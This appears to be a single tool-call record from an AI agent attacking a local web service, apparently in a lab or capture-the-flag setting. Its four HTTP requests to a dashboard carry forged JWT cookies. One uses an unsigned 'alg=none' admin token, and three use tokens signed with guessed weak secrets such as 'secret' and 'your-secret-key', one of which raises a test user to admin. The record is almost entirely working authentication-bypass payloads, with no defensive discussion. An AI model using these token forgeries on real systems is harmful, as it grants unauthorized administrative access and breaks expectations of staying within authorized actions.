# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"jwt_none_admin","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ."},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"alg=none 伪造 admin JWT 访问 dashboard","tool_name":"do_http_request"},{"identifier":"jwt_secret_test_esc","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiYWRtaW4ifQ.j3_-3ONMufBwd14421wDi4SEZidVMKaDgDqdqYIUyNA"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"用密钥 secret 签名将 test 的 user_type 提升为 admin","tool_name":"do_http_request"},{"identifier":"jwt_secret_admin1","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.Xycqc2okqOqfC8xUBRvsUdV_UsS6rBJ8JUN7ZIkWv3g"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"用密钥 secret 伪造 admin JWT","tool_name":"do_http_request"},{"identifier":"jwt_your_key_admin1","params":{"headers":{"Cookie":"auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.RAdcUYXRwq-3-2gnh_tfFbVX1_zqITv2-qu1DZSTo2g"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/dashboard"},"reason":"用密钥 your-secret-key 伪造 admin JWT","tool_name":"do_http_request"}],"identifier":"test_jwt_forgery"}
```

